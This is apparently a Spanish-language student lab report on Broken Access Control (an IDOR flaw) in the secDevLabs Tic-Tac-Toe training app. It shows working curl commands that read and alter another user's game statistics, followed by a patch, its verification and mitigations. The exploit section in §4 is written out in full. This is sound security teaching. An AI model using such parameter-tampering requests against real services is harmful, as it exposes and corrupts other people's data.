# Taller 1: A01:2025 Broken Access Control

Asignatura: Diseño y Desarrollo de Software Seguro
Aplicación objetivo: Tic-Tac-Toe (secDevLabs, `a1/tictactoe`), Node.js/Express + MySQL 5.7
Ambiente: máquina virtual de VirtualBox indicada en el PDF del taller
Repositorio: [github.com/jmurillov1/master-dss/workshop/01-bac](https://github.com/jmurillov1/master-dss/tree/main/workshop/01-bac)

## Infografía

![Infografía resumen](infographic.png)

## 1. Introducción

Hay Broken Access Control (A01 del OWASP Top 10) cuando el sistema no aplica los límites de lo que puede hacer
un usuario autenticado. Aquí el servidor autentica (valida el JWT de la cookie `tictacsession`) pero no
autoriza: acepta el nombre de usuario que envía el cliente. Cualquier usuario autenticado puede leer y
modificar los datos de otro (IDOR, escalada horizontal de privilegios).

## 2. Preparación del ambiente

Pasos según el PDF, en la máquina virtual (VirtualBox):

1. Instalar VirtualBox, descargar la imagen de la VM (10.2 GB) e importarla con *Import Appliance…*.
2. Abrir una terminal en la VM y entrar al directorio del ejercicio:
   ```bash
   cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a1/tictactoe
   make install
   ```
   Esto levanta con docker-compose la API Tic-Tac-Toe (puerto 10005) y MySQL.
3. Abrir Firefox y registrar una cuenta en `http://localhost.:10005/create` para confirmar que el alta
   funciona.

<p align="center">
  <img src="evidence/01-make-install.png" alt="Captura 1: terminal con `make install` terminado" width="700">
  <br>
  <em>Captura 1: terminal con `make install` terminado</em>
</p>
<p align="center">
  <img src="evidence/02-login-page.png" alt="Captura 2: pantalla de login de la aplicación, antes de iniciar sesión" width="700">
  <br>
  <em>Captura 2: pantalla de login de la aplicación, antes de iniciar sesión</em>
</p>
<p align="center">
  <img src="evidence/03-register-userlab1.png" alt="Captura 3: formulario &quot;Create account&quot; con el usuario `userLab1`, antes de enviarlo" width="700">
  <br>
  <img src="evidence/04-register-userlab2.png" alt="Captura 4: formulario &quot;Create account&quot; con el usuario `userLab2`, antes de enviarlo" width="700">
  <br>
  <em>Capturas 3 y 4: registro de las dos cuentas que se usan en todo el informe, `userLab1` y `userLab2`.</em>
</p>

## 3. Reconocimiento: superficie y vector de ataque

Con la pestaña Network de Firefox y el código fuente del cliente:

<p align="center">
  <img src="evidence/05-devtools-jwt-cookie.png" alt="Captura 5: pestaña Network de Firefox sobre `/home`, con las peticiones que dispara el cliente al cargar la página" width="700">
  <br>
  <em>Captura 5: pestaña Network de Firefox sobre `/home`, con las peticiones que dispara el cliente al cargar la página</em>
</p>

| Método | Ruta | Autenticación | Parámetro que controla el cliente |
|---|---|---|---|
| POST | `/create` | no | `username`, `password`, `passwordconf` |
| POST | `/login` | no | `username`, `password` → emite cookie `tictacsession` (JWT) |
| GET | `/statistics/data` | JWT | `user` (query) |
| POST | `/game` | JWT | `user`, `result` (body) |

- La cookie `tictacsession` es un JWT HS256 con payload `{"username":"…","iat":…,"exp":…}`.
- El front (`sender.js`, `statistics.js`) decodifica el JWT y envía el `username` como parámetro; el
  servidor lo usa sin verificarlo.
- Superficie: `GET /statistics/data` y `POST /game`. El parámetro `user` llega directo a
  `SELECT … FROM Statistics WHERE username=?` y a `INSERT … ON DUPLICATE KEY UPDATE`.

Causa raíz en `src/app.js`: `verifyJWT` solo llama a `next()` si el token es válido y no guarda quién es el
usuario. `POST /game` usa `req.body.user` y `GET /statistics/data` usa `req.query.user`, sin compararlos
con la sesión.

### 3.1 La vulnerabilidad según cada actor

| Actor | Qué espera | Qué ocurre |
|---|---|---|
| Usuario legítimo (víctima, `userLab2`) | Que solo él vea y modifique sus estadísticas. | Otro usuario registrado las lee y altera, y él no puede impedirlo ni enterarse. |
| Atacante (autenticado, `userLab1`) | Acceder solo a lo suyo con su JWT. | Cambia `user` y el servidor lo acepta. No rompe la autenticación: edita una petición. |
| Servidor | Decidir en cada petición si el sujeto puede acceder al recurso. | Comprueba que el token es válido, no que el recurso sea del sujeto. Toma el identificador del cliente como cierto. |
| Cliente (front) | Solo presentación. | Decide qué usuario enviar, una decisión de seguridad en un lugar que el atacante controla. |
| Operador | Datos íntegros y confianza de los usuarios. | No distingue una partida real de una inyectada: las peticiones tienen sesión válida y devuelven 200. |

## 4. Explotación (antes del parche)

Con `userLab1` y `userLab2` ya creados, se capturan sus cookies de sesión:

```bash
BASE='http://localhost.:10005'

# Login y captura de la cookie de sesión
curl -s -c cookies1.txt "$BASE/login" --data-urlencode 'username=userLab1' --data-urlencode 'password=Passw0rd1'
curl -s -c cookies2.txt "$BASE/login" --data-urlencode 'username=userLab2' --data-urlencode 'password=Passw0rd2'

# Payload del JWT de userLab1
grep tictacsession cookies1.txt | awk '{print $7}' | cut -d. -f2 | tr '_-' '/+' | base64 -d
# {"username":"userLab1","iat":1796503165,"exp":1796506765}
```

`userLab2` juega 2 partidas legítimas (1 win, 1 lose). Después, con la sesión de `userLab1`:

**a) Lectura de datos ajenos (GET)**

```bash
curl -s -b cookies1.txt "$BASE/statistics/data?user=userLab2"
```
```json
{"chartData":[{"y":50,"label":"Wins"},{"y":0,"label":"Ties"},{"y":50,"label":"Loses"}],"numbers":{"games":2,"wins":1,"ties":0,"loses":1}}
```

<p align="center">
  <img src="evidence/06-get-read-attack.png" alt="Captura 6: terminal mostrando la lectura cruzada, con la cookie de `userLab1` leyendo datos de `userLab2`" width="700">
  <br>
  <em>Captura 6: terminal mostrando la lectura cruzada, con la cookie de `userLab1` leyendo datos de `userLab2`</em>
</p>

**b) Modificación de datos ajenos (POST)**: 5 derrotas inyectadas a `userLab2`

```bash
for i in 1 2 3 4 5; do
  curl -s -b cookies1.txt "$BASE/game" --data-urlencode 'user=userLab2' --data-urlencode 'result=lose'
done            # HTTP 200 en las 5 peticiones
curl -s -b cookies1.txt "$BASE/statistics/data?user=userLab2"
```
```json
{"chartData":[{"y":14.28…,"label":"Wins"},{"y":0,"label":"Ties"},{"y":85.71…,"label":"Loses"}],"numbers":{"games":7,"wins":1,"ties":0,"loses":6}}
```

<p align="center">
  <img src="evidence/07-post-write-attack.png" alt="Captura 7: terminal mostrando las 5 derrotas inyectadas y las estadísticas de `userLab2` alteradas" width="700">
  <br>
  <em>Captura 7: terminal mostrando las 5 derrotas inyectadas y las estadísticas de `userLab2` alteradas</em>
</p>

Resultado: las estadísticas de `userLab2` pasaron de 2 juegos y 1 derrota a 7 juegos y 6 derrotas. El script
`evil.sh` del repositorio repite la escritura 100 veces. Con las cadenas del PDF:

```bash
curl -s 'http://localhost.:10005/statistics/data?user=userLilian1' -b 'tictacsession=<JWT_USUARIO_1>'
curl -s -b 'tictacsession=<JWT_USUARIO_1>' 'http://localhost.:10005/game' --data-binary 'user=userLilian2&result=lose'
```

## 5. Impacto

| Actor | Impacto |
|---|---|
| Víctima | Pierde la fiabilidad de su historial y expone sus datos. Con datos reales (puntajes, saldos, pedidos) el mismo defecto daría acceso a ellos. |
| Atacante | Lee y escribe los datos de cualquier usuario cuyo nombre conozca. Los nombres son enumerables: `/create` responde "Username isn't available". El ataque es barato y automatizable. |
| Operador | Pierde la integridad de la base de datos y la confianza en las estadísticas. Es difícil de detectar porque las peticiones parecen legítimas. Según los datos, podría haber incumplimiento de normas de protección de datos. |
| Otros usuarios | Si las estadísticas alimentaran rankings o premios, el atacante podría manipular la competencia. |

Severidad en este laboratorio: media-alta. El alcance es acotado (estadísticas), pero se puede escribir sobre datos ajenos. Con datos sensibles sería alta.

## 6. Propiedades del software vulneradas

| Propiedad | Justificación |
|---|---|
| Confidencialidad | `GET /statistics/data?user=userLab2` entrega datos de `userLab2` a otro usuario (§4a). El servidor no aplica la regla "cada usuario accede solo a sus datos". |
| Integridad | `POST /game` con `user=userLab2` modifica registros ajenos: pasaron de 2 a 7 juegos sin su participación (§4b). |
| Trazabilidad | Los datos cambiados quedan a nombre de `userLab2` aunque la acción vino de `userLab1`. |
| Disponibilidad (secundaria) | Sin límite de tasa, la automatización (`evil.sh`) puede llenar el sistema de datos falsos. |

## 7. Principios de diseño incumplidos

Principios de diseño seguro de la clase (con referencia a Saltzer y Schroeder y a OWASP Secure Design Principles).

| Principio | Cómo se incumple |
|---|---|
| Seguridad por defecto | Si `user` no coincide con la sesión, el servidor permite en lugar de denegar. |
| Privilegios mínimos | Todo usuario autenticado puede leer y escribir los datos de todos los demás. |
| Validación de datos de entrada | Se valida el token, pero no que el sujeto pueda acceder al recurso pedido: la identidad viene de un parámetro editable (`user`) y de un front que decodifica el JWT. |
| Defensa en profundidad | No hay una segunda barrera, como el registro de accesos rechazados o un límite de tasa. |
| Separación de funciones | `verifyJWT` solo autentica. No existe una capa de autorización. |
| Evitar la seguridad por oscuridad | Se suponía que nadie conocería otros nombres de usuario, pero son enumerables. |

## 8. Mitigación

### 8.1 Parche aplicado (`src/app.js`)

1. `verifyJWT` guarda la identidad verificada: `req.user = decoded.username`.
2. `POST /game` y `GET /statistics/data` comparan `user` con `req.user` y responden 403 si no coinciden.

```js
// verifyJWT
req.user = decoded.username          // la identidad sale del token firmado, no del cliente
next();

// /game y /statistics/data
if (user !== req.user){ return res.sendStatus(403) }
```

El front no cambia: ya envía su propio `username`.

<p align="center">
  <img src="evidence/08-patched-code.png" alt="Captura 8: código de `src/app.js` editado, con la comprobación `user !== req.user`" width="700">
  <br>
  <em>Captura 8: código de `src/app.js` editado, con la comprobación `user !== req.user`</em>
</p>

### 8.2 Verificación después del parche

Tras editar `src/app.js`, se reconstruye solo la API y se conserva la base de datos:

```bash
cd /home/osboxes/Documents/secDevLabs/owasp-top10-2021-apps/a1/tictactoe
docker-compose -f deployments/docker-compose.yml up -d --build api
```

Se repite la lectura cruzada desde la sesión de `userLab1`, se piden sus propios datos y se repite también la
escritura, que en una verificación anterior había quedado sin probar:

| Prueba | Resultado |
|---|---|
| `GET /statistics/data?user=userLab2` (sesión `userLab1`) | `Forbidden` (403) |
| `GET /statistics/data?user=userLab1` (propio, sesión `userLab1`) | 200, con sus propios datos (1 juego, 1 victoria) |
| `POST /game` con `user=userLab2` (sesión `userLab1`) | 403, sin registrar la derrota |

Las tres pruebas se hicieron sobre una base de datos que se tuvo que reconstruir a mitad de la sesión, por
un fallo de arranque de MySQL ajeno al parche (corrupción de los archivos de registro de InnoDB tras un
reinicio forzado del contenedor). Las cuentas no se perdieron, pero `userLab2` volvió a quedar en 2 juegos
(1 victoria, 1 derrota) en vez de los 7 de la explotación de §4. El código corregido se comportó igual con
los dos estados de la base de datos: bloqueó el acceso cruzado, tanto en lectura como en escritura, y dejó
pasar el acceso a los propios datos.

<p align="center">
  <img src="evidence/09-after-403.png" alt="Captura 9: terminal mostrando el acceso cruzado en lectura bloqueado con `Forbidden` tras el parche" width="700">
  <br>
  <em>Captura 9: terminal mostrando el acceso cruzado en lectura bloqueado con `Forbidden` tras el parche</em>
</p>
<p align="center">
  <img src="evidence/10-legitimate-use-ok.png" alt="Captura 10: terminal mostrando la lectura de los propios datos de `userLab1` en 200" width="700">
  <br>
  <em>Captura 10: terminal mostrando la lectura de los propios datos de `userLab1` en 200</em>
</p>
<p align="center">
  <img src="evidence/11-post-blocked.png" alt="Captura 11: terminal mostrando el intento de escritura sobre `userLab2` bloqueado con 403, y sus datos sin cambios" width="700">
  <br>
  <em>Captura 11: terminal mostrando el intento de escritura sobre `userLab2` bloqueado con 403, y sus datos sin cambios</em>
</p>

### 8.3 Técnicas de mitigación según marcos de referencia

Marcos: OWASP Top 10:2025 A01 (sección *How to prevent*), OWASP ASVS (autorización: V8 en ASVS 5.0, V4 en
4.0.3), OWASP Authorization Cheat Sheet y OWASP API Security Top 10 API1 (BOLA).

| # | Técnica | Marco | Por qué mitiga | En el laboratorio |
|---|---|---|---|---|
| 1 | Denegar por defecto | A01 / Authorization Cheat Sheet | Elimina el "permitir si no hay regla" que causó el IDOR. | 403 si `user !== req.user` |
| 2 | Tomar la identidad del token verificado, no de parámetros | ASVS / API1 BOLA | El atacante deja de elegir el usuario sobre el que opera. | `req.user = decoded.username` |
| 3 | Control de acceso centralizado (middleware) | A01 | Evita comprobaciones dispersas u olvidadas. | Propuesto: middleware `authorizeOwner` |
| 4 | Validación de entrada con lista blanca | ASVS | Reduce la superficie sobre `result` y `user`. | `win\|lose\|tie` |
| 5 | Registrar fallos de acceso y alertar si se repiten | A01 / A09 | Detecta ataques automatizados como `evil.sh`. | Propuesto: loguear los 403 |
| 6 | Limitar la tasa de peticiones | A01 | Frena la automatización y la enumeración. | Propuesto: `express-rate-limit` |
| 7 | Pruebas automatizadas de autorización (A no accede a B) | ASVS / SSDLC | Evita regresiones. | Propuesto: tests con dos usuarios |

## 9. Conclusiones y recomendaciones

Conclusiones:

1. La aplicación autentica pero no autoriza a nivel de objeto: es un IDOR horizontal (A01:2025). El fallo es de
   diseño: el cliente decide qué recurso se accede.
2. El ataque es trivial (cambiar un parámetro) y se reprodujo con `curl`: lectura y escritura de datos ajenos
   (§4), con efecto medido (2 → 7 juegos).
3. Se afectan confidencialidad e integridad (§5, §6) y se incumplen seguridad por defecto, privilegios mínimos y
   validación de datos de entrada (§7).
4. El parche es pequeño (identidad desde el token y comprobación en el servidor) y se verificó: el acceso
   cruzado queda bloqueado tanto en lectura como en escritura (403/`Forbidden`), y la lectura de los propios
   datos sigue funcionando (§8.2).

Recomendaciones, por prioridad:

1. Quitar el parámetro `user` de la API y usar siempre la identidad de la sesión. Corrige la causa y evita que
   el error reaparezca.
2. Centralizar la autorización en un middleware y cubrirla con pruebas de dos usuarios.
3. Registrar los 403 y limitar la tasa de peticiones.
